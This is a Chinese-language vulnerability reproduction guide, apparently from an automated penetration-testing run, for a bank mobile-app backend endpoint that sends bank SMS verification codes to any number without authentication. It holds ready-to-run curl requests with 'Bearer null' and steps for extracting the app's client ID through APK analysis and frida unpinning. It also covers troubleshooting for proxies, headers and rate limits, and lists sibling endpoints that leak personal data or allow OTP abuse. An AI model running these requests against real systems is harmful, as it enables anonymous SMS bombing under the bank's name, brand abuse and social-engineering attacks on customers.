# 移动银行 BFF POST /mensajes/verificar/telefono：匿名向任意手机号触发银行短信验证码

> 与同 BFF 的 `mensajes/verificar/mail`（邮箱通道，已实测 5/5 实收，见 `ibm-apic-mobile-bff-mensajes-verificar-mail-unauth-otp-email`）同构；本文是**短信通道**的独立端点实证。原邮箱条目仅把本端点列为"契约推测/未验证"，本文将其升为已证。

## 0. 一句话

只要拿到 App 内置的 `X-IBM-Client-Id`，`authorization: Bearer null`（无任何用户 JWT/session）即可 POST `.../mobile-individuos/v1.0/mensajes/verificar/telefono`，由银行真实短信通道向**请求体 `celular` 指定的任意号码**下发验证码；`id_persona` 可传任意整数（合成/不存在均受理），号码与主体均不校验归属。

## 1. 结论 / 适用面

移动 App 的 BFF 部署在 IBM API Connect（DataPower）数据面后，客户端门只校验 `X-IBM-Client-Id`（uuid4 形态、App 内置、无需 secret）。穿过该门后本端点：

- 不校验用户会话：`authorization: Bearer null` 通过；
- 不校验 `id_persona` 存在性与归属：合成值 `12416431` 直接受理；
- 收件人取自请求体 `celular`，与 `id_persona` 指向的记录无关；
- 返回 `201 {"id_mensaje":<n>,"estado":"ENVIADO"}`，即已受理入队。

危害面：匿名短信轰炸（以银行名义）、发信成本/通道滥用、社工与 OTP 流程前置原语；与匿名读 PII、匿名邮箱 OTP 叠加构成同一 BFF 的成组鉴权缺失。

**局限（决定定级上限）**：响应只证明服务端受理入队（`ENVIADO`），本轮未持自控可收短信的号码，因此**未证明短信真实落达目标号码**，也未用真实 SMS 码完成 doble-factor 的 SMS 分支核销。引用时不要写成"已可绕过短信双因子"。

## 2. 前置条件

1. 一个有效 `X-IBM-Client-Id`（uuid4）。获取：App 运行时抓包（AVD + frida 去 pin + mitmdump），或 `strings -a apk/lib/*/libapp.so`，或未加固旧版 APK 静态提取。
2. **不需要** `X-IBM-Client-Secret`、账号、口令、Cookie、用户 Bearer、sessionid。
3. 完整移动端头集（同一 App 抓包原样复制）：`x-canal: MOBI`、`x-usuario: <形如 GSCORP/SM12345>`、`operative-system-arq: android`、`app-version: 1.09.73`、`content-type: application/json`。
4. 目标形如 `https://<API_HOST>/<org>/<catalog>/public/canales-individuos/mobile-individuos/v1.0/`，公网可达。
5. 本机有代理时必须 `curl --noproxy '*'`（或 Python `trust_env=False`），否则会拿到代理页造成假响应；限速 ≥3.5s/请求。
6. 若要验证"真实落达"，需自控可收短信的号码（自有 SIM / 虚拟号）。没有就只能证到"受理入队"。

## 3. 复现步骤

### 3.1 主请求（判据①：匿名受理）

```bash
curl -sS --noproxy '*' -i \
  -X POST 'https://<API_HOST>/<org>/<catalog>/public/canales-individuos/mobile-individuos/v1.0/mensajes/verificar/telefono' \
  -H 'x-ibm-client-id: <REDACTED_CLIENT_ID>' \
  -H 'x-canal: MOBI' \
  -H 'x-usuario: <抓包值，形如 GSCORP/SM12345>' \
  -H 'authorization: Bearer null' \
  -H 'operative-system-arq: android' \
  -H 'app-version: 1.09.73' \
  -H 'content-type: application/json' \
  --data '{"id_persona":12416431,"celular":"<目标手机号>"}'
```

期望回显：

```
HTTP/1.1 201 Created
X-RateLimit-Limit: name=rate-limit,100;
X-RateLimit-Remaining: 0
{"id_mensaje":577539789,"estado":"ENVIADO"}
```

`id_persona` 用合成/不存在的值仍 201 → 同时证明无会话校验、无 persona 存在性/归属校验；`celular` 是请求方自填 → 证明收件人取自 body。

### 3.2 字段契约定标（判据②：收件人字段确为 celular）

同一端点、同一头集，仅改 body：

| body | 回显 | 含义 |
|---|---|---|
| `{}` | 500 `{"codigo":"GENERIC_ERROR","errores":[{"origen":"NullPointerException"}]}` | 缺字段在业务层 NPE，非 401（已过用户门） |
| `{"id_persona":12416431}` | 500 `origen=BadRequest` `detalle="400 Bad Request"` | 缺 celular 被拒 |
| `{"id_persona":12416431,"telefono":"..."}` | 500 `origen=BadRequest` | 字段名不是 telefono |
| `{"id_persona":12416431,"numero_telefono":"..."}` | 500 `origen=BadRequest` | 同上 |
| `{"id_persona":12416431,"telefono":{"numero":"..."}}` | 500 `origen=BadRequest` | 嵌套写法无效 |
| `{"id_persona":12416431,"celular":"..."}` | **201 ENVIADO** | 唯一生效写法 → 收件人字段绑定确认 |

### 3.3 路由存在性（判据③：排除软 404）

```bash
curl -sS --noproxy '*' -i \
  -X GET 'https://<API_HOST>/<org>/<catalog>/public/canales-individuos/mobile-individuos/v1.0/mensajes/verificar/telefono'
```

期望：

```
HTTP/1.1 405
{"httpCode":"405","httpMessage":"Method Not Allowed"}
```

### 3.4 完整闭包（可选，需自控号码）

把 `celular` 换成自控可收短信号码 → 收到银行品牌短验证码 = 收件人由 body 控制 + 真实投递双证。再做 `mensajes/verificar/otp`（携带 `token_otp`/`id_persona`/`medio`）确认 SMS 分支能否核销。

## 4. 判据速查

| 现象 | 含义 |
|---|---|
| 201 + `{"estado":"ENVIADO"}`，且 persona 为合成值、号码自填 | 命中：匿名任意号码触发短信原语 |
| 201 但自控号码未收到短信 | 仅"受理未投递"，需换号码/时段复测，不得升级为"已投递" |
| 500 `NullPointerException`（body `{}`） | 端点存在、无用户会话门，缺字段在业务层炸 |
| 500 `origen=BadRequest`（缺/错 celular） | 收件人字段绑定确认；也是别名对照手段 |
| 405 Method Not Allowed（GET） | 路由存在、仅 POST（排除软 404） |
| 401 / 96B `Invalid client id or secret.` | 未过 APIC 客户端门（缺/错 client-id） |
| 401 `El token ha expirado o no es válido` | 已过门但该端点要用户令牌（对照组正常表现，非本漏洞） |
| 406 `No están completos todos los headers requeridos` | 缺渠道/设备头（x-canal/x-usuario/operative-system-arq/app-version） |
| 96B `API not found for requested URI` | org/catalog/路径写错，不是门拒绝 |

## 5. 常见失败原因

1. **走系统代理** → 假 200/假 401/代理页。必须 `--noproxy '*'` 或 `trust_env=False`。
2. **缺渠道/设备头** → 406 `headers requeridos`。整套头从同一 App 抓包复制。
3. **client-id 用了别的渠道或已换** → 401 96B。
4. **只测一次就下结论** → 必须做 §3.2 字段对照与 §3.3 方法对照，否则无法区分"端点不存在/鉴权拦截/契约不符"。
5. **把 201 当"已投递"** → 没有自控号码闭环时只能说受理入队。
6. **请求过快** → `X-RateLimit-Remaining: 0`（100 次/窗口），后续可能 429。

## 6. 边界与红线

- 只对自控号码验证；不要对真实客户手机批量投递，不要在生产的 `envia_doble_factor`（按登记手机号发码）上对真实客户触发。
- 危害定级：匿名短信触发/资源与品牌滥用/OTP 流程前置，**不是**账户接管；未取得真实 SMS 码前不得宣称可绕过短信双因子。
- 同 BFF 兄弟端点（不同端点、不同利用点，定性分别陈述）：
  - `mensajes/verificar/mail` 邮箱通道 —— 已实测实收（`ibm-apic-mobile-bff-mensajes-verificar-mail-unauth-otp-email`）；
  - `mensajes/verificar/otp` —— 匿名完成真实客户邮箱 OTP 校验/挑战污染（`ibm-apic-mobile-bff-verificar-otp-real-persona-email-ownersh`）；
  - `mensajes/mail_nombre_usuario` 匿名写（`ibm-apic-mobile-bff-mensajes-mail-nombre-usuario-unauth-writ`）；
  - `individuo/datos-contacto` 匿名 IDOR 读 PII（`ibm-apic-mobile-bff-datos-contacto-idpersona-unauth-idor-pii`）。
- 证伪条件：换成不存在号码 / 改 `id_persona` 后返回 4xx 业务拒绝，或该端点要求真实 JWT，或 201 但换任何号码都无发送记录 —— 则本条不成立。实测 `Bearer null` + 合成 persona + 自填号码均 201，反向结果。

## 7. 证据

2026-11-12 17:51 UTC，ARTEX 执行机 `curl --noproxy '*'`（Chrome131 UA，间隔 3.8s），产物 `/opt/artex/data/tasks/3/i36104/{T0..T6}.{hdr,body}` + `t_contract.sh`。核心：T3.hdr/T3.body = 201 `{"id_mensaje":577539789,"estado":"ENVIADO"}`。